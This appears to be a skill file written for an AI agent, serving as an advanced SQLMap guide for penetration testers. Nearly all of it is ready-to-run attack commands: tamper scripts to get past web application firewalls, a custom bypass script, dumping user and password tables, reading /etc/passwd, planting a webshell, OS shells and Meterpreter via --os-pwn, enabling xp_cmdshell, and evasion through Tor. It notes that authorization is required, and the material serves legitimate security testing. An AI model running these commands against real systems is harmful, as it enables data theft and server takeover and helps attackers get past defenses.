---
name: sqlmap-advanced-guide
description: SQLMap advanced usage including tamper scripts, risk/level configuration, second-order injection, custom injection points, --os-shell/--os-pwn, WAF bypass techniques, batch mode, custom user-agent, proxy/tor configuration, output file analysis. Use when performing advanced SQL injection with SQLMap.
---

# SQLMap Advanced Guide

## Purpose

Provide advanced guidance for using SQLMap beyond basic automated SQL injection detection. Covers tamper script usage and creation, risk and level tuning, second-order injection testing, WAF bypass techniques, OS command execution, and integration with proxies and Tor. Serves as a practical reference for penetration testers who need to exploit SQL injection vulnerabilities in hardened or filtered environments.

## Prerequisites

- SQLMap installed (latest from GitHub recommended: `git clone https://github.com/sqlmapproject/sqlmap.git`)
- Python 3.x runtime environment
- Target URL or request file with identified or suspected injection points
- Burp Suite or similar proxy for capturing requests
- Written authorization for SQL injection testing
- Understanding of SQL syntax for target DBMS (MySQL, MSSQL, PostgreSQL, Oracle, SQLite)

## Core Workflow

### Phase 1 - Basic Configuration and Target Setup

1. Identify injection points from manual testing or scanner output
2. Configure SQLMap with appropriate target parameters
3. Set authentication and session handling
4. Choose detection level and risk settings

```bash
# Basic URL-based testing
sqlmap -u "https://target.com/page?id=1" --batch

# POST request testing
sqlmap -u "https://target.com/login" \
  --data="username=admin&password=test" --batch

# Test from saved Burp Suite request
# Save request from Burp (right-click > Copy to file)
sqlmap -r request.txt --batch

# Cookie-based injection
sqlmap -u "https://target.com/dashboard" \
  --cookie="session=abc123; user_id=1*" --batch
# The * marks the injection point

# Header-based injection
sqlmap -u "https://target.com/api/data" \
  --headers="X-Forwarded-For: 127.0.0.1*\nX-Custom: value" --batch

# Custom injection point marker
sqlmap -u "https://target.com/page?id=1" -p id --batch
# Or use * in the URL
sqlmap -u "https://target.com/page/1*/details" --batch

# Level and risk configuration
# Level (1-5): controls number of tests and injection points
# 1 = default tests on GET/POST parameters
# 2 = adds Cookie header testing
# 3 = adds User-Agent and Referer header testing
# 4-5 = adds more payloads and edge cases
#
# Risk (1-3): controls payload aggressiveness
# 1 = default, safe payloads only
# 2 = adds time-based heavy queries
# 3 = adds OR-based boolean injection (may modify data!)

sqlmap -u "https://target.com/page?id=1" \
  --level=5 --risk=3 --batch

# Authentication
sqlmap -u "https://target.com/page?id=1" \
  --auth-type=Basic --auth-cred="user:pass" --batch

# Session token in custom header
sqlmap -u "https://target.com/api?id=1" \
  --headers="Authorization: Bearer eyJhbG..." --batch
```

### Phase 2 - Tamper Scripts for WAF Bypass

1. Identify WAF or filtering mechanisms in place
2. Select appropriate tamper scripts based on the filter
3. Chain multiple tamper scripts for layered bypass
4. Create custom tamper scripts for unique filtering scenarios

```bash
# List available tamper scripts
sqlmap --list-tampers

# Common tamper scripts and their use cases:

# Space bypass (replace spaces)
sqlmap -u "URL" --tamper=space2comment        # Replace space with /**/
sqlmap -u "URL" --tamper=space2dash           # Replace space with --\n
sqlmap -u "URL" --tamper=space2mssqlblank     # MSSQL blank characters
sqlmap -u "URL" --tamper=space2plus           # Replace space with +

# Case manipulation
sqlmap -u "URL" --tamper=randomcase           # RaNdOm CaSe
sqlmap -u "URL" --tamper=uppercase            # UPPERCASE keywords

# Encoding bypass
sqlmap -u "URL" --tamper=charencode           # URL-encode characters
sqlmap -u "URL" --tamper=chardoubleencode     # Double URL-encode
sqlmap -u "URL" --tamper=base64encode         # Base64 encode payload
sqlmap -u "URL" --tamper=htmlencode           # HTML entity encode

# Comment injection
sqlmap -u "URL" --tamper=halfversionedmorekeywords  # MySQL versioned comments
sqlmap -u "URL" --tamper=versionedkeywords          # MySQL /*!keyword*/
sqlmap -u "URL" --tamper=between                    # Replace > with BETWEEN
sqlmap -u "URL" --tamper=equaltolike                # Replace = with LIKE

# WAF-specific bypasses
sqlmap -u "URL" --tamper=modsecurityversioned       # ModSecurity bypass
sqlmap -u "URL" --tamper=modsecurityzeroversioned   # ModSecurity zero-version

# Chain multiple tamper scripts (comma-separated)
sqlmap -u "URL" \
  --tamper=space2comment,randomcase,between,charencode \
  --batch

# Cloudflare / generic WAF bypass combination
sqlmap -u "URL" \
  --tamper=between,randomcase,space2comment,charencode \
  --random-agent --delay=2 --batch

# Custom tamper script template
# Save as: tamper/custom_tamper.py
```

```python
# Custom tamper script: tamper/custom_bypass.py
#!/usr/bin/env python3
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Custom tamper: replaces UNION with UN/**/ION
    and SELECT with SE/**/LECT
    """
    if payload:
        payload = payload.replace("UNION", "UN/**/ION")
        payload = payload.replace("SELECT", "SE/**/LECT")
        payload = payload.replace("union", "un/**/ion")
        payload = payload.replace("select", "se/**/lect")
        payload = payload.replace(" ", "/**/")
    return payload
```

```bash
# Use custom tamper script
sqlmap -u "URL" --tamper=custom_bypass --batch
```

### Phase 3 - Second-Order and Advanced Injection

1. Identify second-order injection scenarios
2. Configure SQLMap for second-order testing
3. Test stored procedure injection
4. Handle complex multi-step injection workflows

```bash
# Second-order injection
# Payload is injected in one page and triggered in another
sqlmap -u "https://target.com/register" \
  --data="username=test&email=payload_here" \
  --second-url="https://target.com/profile" \
  --batch

# Second-order with request file
sqlmap -r register_request.txt \
  --second-req=profile_request.txt \
  --batch

# Custom injection point with prefix/suffix
sqlmap -u "https://target.com/page?id=1" \
  --prefix="')" --suffix="-- -" --batch

# Test specific technique only
# B = Boolean-based blind
# E = Error-based
# U = UNION query-based
# S = Stacked queries
# T = Time-based blind
# Q = Inline queries
sqlmap -u "URL" --technique=BEU --batch

# Force specific DBMS
sqlmap -u "URL" --dbms=mysql --batch
sqlmap -u "URL" --dbms=mssql --batch
sqlmap -u "URL" --dbms=postgresql --batch

# Specify DBMS version for optimized payloads
sqlmap -u "URL" --dbms="MySQL 5.7" --batch

# Test with specific SQL injection payload
sqlmap -u "URL" --sql-query="SELECT version()" --batch

# UNION column count specification
sqlmap -u "URL" --union-cols=5 --batch
sqlmap -u "URL" --union-char=NULL --batch
sqlmap -u "URL" --union-from=dual --batch  # Oracle

# Test JSON parameters
sqlmap -u "https://target.com/api" \
  --data='{"id": 1, "name": "test"}' \
  --headers="Content-Type: application/json" \
  --batch
```

### Phase 4 - Data Extraction and Enumeration

1. Enumerate databases, tables, and columns
2. Extract targeted data from identified tables
3. Search for specific data patterns
4. Dump credentials and sensitive information

```bash
# Database enumeration
sqlmap -u "URL" --dbs --batch                    # List databases
sqlmap -u "URL" -D dbname --tables --batch       # List tables
sqlmap -u "URL" -D dbname -T users --columns --batch  # List columns
sqlmap -u "URL" -D dbname -T users --dump --batch     # Dump table

# Dump specific columns
sqlmap -u "URL" -D dbname -T users \
  -C "username,password,email" --dump --batch

# Dump with row limits
sqlmap -u "URL" -D dbname -T users --dump \
  --start=1 --stop=100 --batch

# Search for interesting tables/columns
sqlmap -u "URL" --search -T user --batch          # Search for tables
sqlmap -u "URL" --search -C password --batch       # Search for columns

# Current database info
sqlmap -u "URL" --current-user --batch
sqlmap -u "URL" --current-db --batch
sqlmap -u "URL" --hostname --batch
sqlmap -u "URL" --is-dba --batch

# Password hash cracking
sqlmap -u "URL" -D dbname -T users \
  -C "username,password" --dump \
  --passwords --batch

# Read files from server (requires FILE privilege)
sqlmap -u "URL" --file-read="/etc/passwd" --batch
sqlmap -u "URL" --file-read="C:\\Windows\\win.ini" --batch

# Write files to server (requires FILE privilege)
sqlmap -u "URL" --file-write="./webshell.php" \
  --file-dest="/var/www/html/shell.php" --batch
```

### Phase 5 - OS Command Execution

1. Attempt OS shell access through SQL injection
2. Use appropriate technique based on DBMS type
3. Escalate from SQL injection to system command execution
4. Deploy Meterpreter through SQL injection

```bash
# Interactive OS shell
sqlmap -u "URL" --os-shell --batch
# MySQL: uses UDF or INTO OUTFILE
# MSSQL: uses xp_cmdshell
# PostgreSQL: uses COPY FROM PROGRAM

# OS command execution (single command)
sqlmap -u "URL" --os-cmd="whoami" --batch

# Meterpreter shell through SQL injection
sqlmap -u "URL" --os-pwn --batch
# Sets up Metasploit handler and injects payload

# SQL shell (interactive SQL query execution)
sqlmap -u "URL" --sql-shell --batch

# Registry operations (Windows/MSSQL)
sqlmap -u "URL" --reg-read --reg-key="HKLM\\SOFTWARE\\Microsoft" \
  --reg-value="Version" --batch

# MSSQL specific: enable xp_cmdshell
sqlmap -u "URL" --sql-query="EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;" \
  --batch

# MySQL specific: UDF injection
sqlmap -u "URL" --udf-inject --batch
```

### Phase 6 - Proxy, Tor, and Evasion Configuration

1. Configure proxy for traffic inspection
2. Route through Tor for anonymity
3. Configure delays and threading for stealth
4. Use custom user agents and headers

```bash
# Proxy configuration
sqlmap -u "URL" --proxy="http://127.0.0.1:8080" --batch  # Burp proxy
sqlmap -u "URL" --proxy="socks5://127.0.0.1:9050" --batch  # SOCKS proxy

# Tor configuration
sqlmap -u "URL" --tor --tor-type=SOCKS5 --check-tor --batch

# Custom user agent
sqlmap -u "URL" --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64)" --batch
sqlmap -u "URL" --random-agent --batch  # Random UA per request

# Delay between requests
sqlmap -u "URL" --delay=2 --batch           # 2 second delay
sqlmap -u "URL" --safe-freq=5 --batch       # Visit safe URL every 5 requests
sqlmap -u "URL" --safe-url="https://target.com/" --batch

# Threading
sqlmap -u "URL" --threads=5 --batch         # 5 concurrent threads (max 10)

# Timeout configuration
sqlmap -u "URL" --timeout=60 --batch        # 60 second timeout
sqlmap -u "URL" --retries=5 --batch         # Retry 5 times on failure

# Null connection for faster boolean testing
sqlmap -u "URL" --null-connection --batch

# Keep-alive for persistent connections
sqlmap -u "URL" --keep-alive --batch

# Custom HTTP method
sqlmap -u "URL" --method=PUT --batch

# Ignore HTTP error codes
sqlmap -u "URL" --ignore-code=401 --batch

# Evaluate Python code in parameters
sqlmap -u "https://target.com/page?token=1&id=1" \
  --eval="import hashlib; token=hashlib.md5(id.encode()).hexdigest()" \
  --batch
```

### Phase 7 - Output Analysis and Reporting

1. Review SQLMap output files and session data
2. Extract relevant findings for reporting
3. Document exploitation chain and impact
4. Clean up test data and artifacts

```bash
# Output directory structure
# ~/.sqlmap/output/TARGET/
# ├── log              # Full scan log
# ├── session.sqlite   # Session data (resume capability)
# ├── target.txt       # Target URL and parameters
# └── dump/            # Dumped data
#     └── DBNAME/
#         └── TABLE.csv # Dumped table data

# Resume interrupted scan
sqlmap -u "URL" --batch  # Automatically resumes from session

# Flush session (start fresh)
sqlmap -u "URL" --flush-session --batch

# Save and load command history
sqlmap -u "URL" --save=engagement_config.txt
sqlmap --load=engagement_config.txt

# Verbose output levels
sqlmap -u "URL" -v 0 --batch  # Show only Python tracebacks and errors
sqlmap -u "URL" -v 1 --batch  # Default: show info messages
sqlmap -u "URL" -v 2 --batch  # Show debug messages
sqlmap -u "URL" -v 3 --batch  # Show injected payloads
sqlmap -u "URL" -v 4 --batch  # Show HTTP requests
sqlmap -u "URL" -v 5 --batch  # Show HTTP responses headers
sqlmap -u "URL" -v 6 --batch  # Show HTTP responses body

# Traffic logging for evidence
sqlmap -u "URL" -t /path/to/traffic.log --batch

# Generate report-friendly output
sqlmap -u "URL" --dump -D db -T users \
  --dump-format=CSV --batch
sqlmap -u "URL" --dump -D db -T users \
  --dump-format=HTML --batch

# Batch processing multiple targets
# targets.txt format: one URL per line
sqlmap -m targets.txt --batch --output-dir=/path/to/results

# Crawl and test entire site
sqlmap -u "https://target.com/" --crawl=3 --batch
sqlmap -u "https://target.com/" --crawl=3 --forms --batch
```

## Quick Reference

| Item | Detail |
|------|--------|
| Basic Test | `sqlmap -u "URL" --batch` |
| Full Auto | `sqlmap -u "URL" --level=5 --risk=3 --batch` |
| From Burp Request | `sqlmap -r request.txt --batch` |
| List Databases | `--dbs` |
| List Tables | `-D dbname --tables` |
| Dump Table | `-D dbname -T table --dump` |
| OS Shell | `--os-shell` |
| Tamper Scripts | `--tamper=space2comment,randomcase` |
| WAF Bypass Combo | `--tamper=between,randomcase,space2comment --random-agent` |
| Second Order | `--second-url="URL"` or `--second-req=file.txt` |
| Techniques | `--technique=BEUSTQ` (Boolean, Error, Union, Stack, Time, Inline) |
| Proxy | `--proxy="http://127.0.0.1:8080"` |
| Output Directory | `~/.sqlmap/output/TARGET/` |
| Resume Scan | Automatic from session; `--flush-session` to restart |

## Constraints

- Never use `--risk=3` against production databases without explicit authorization (OR-based injection can modify data)
- Always use `--batch` in automated/scripted runs to avoid interactive prompts
- Use `--delay` and `--safe-freq` when testing production systems to avoid performance impact
- Never store dumped production data on unauthorized systems; encrypt all extracted data
- Document all extraction activities for the engagement report
- Use `--forms` and `--crawl` cautiously as they may test unintended injection points
- The `--os-shell` and `--os-pwn` features should only be used when OS-level access is in scope
- File read/write operations require appropriate database privileges (FILE for MySQL)
- Tamper scripts may need to be combined in a specific order; test combinations in lab first
- Remove all test artifacts (uploaded shells, modified data) after engagement completion
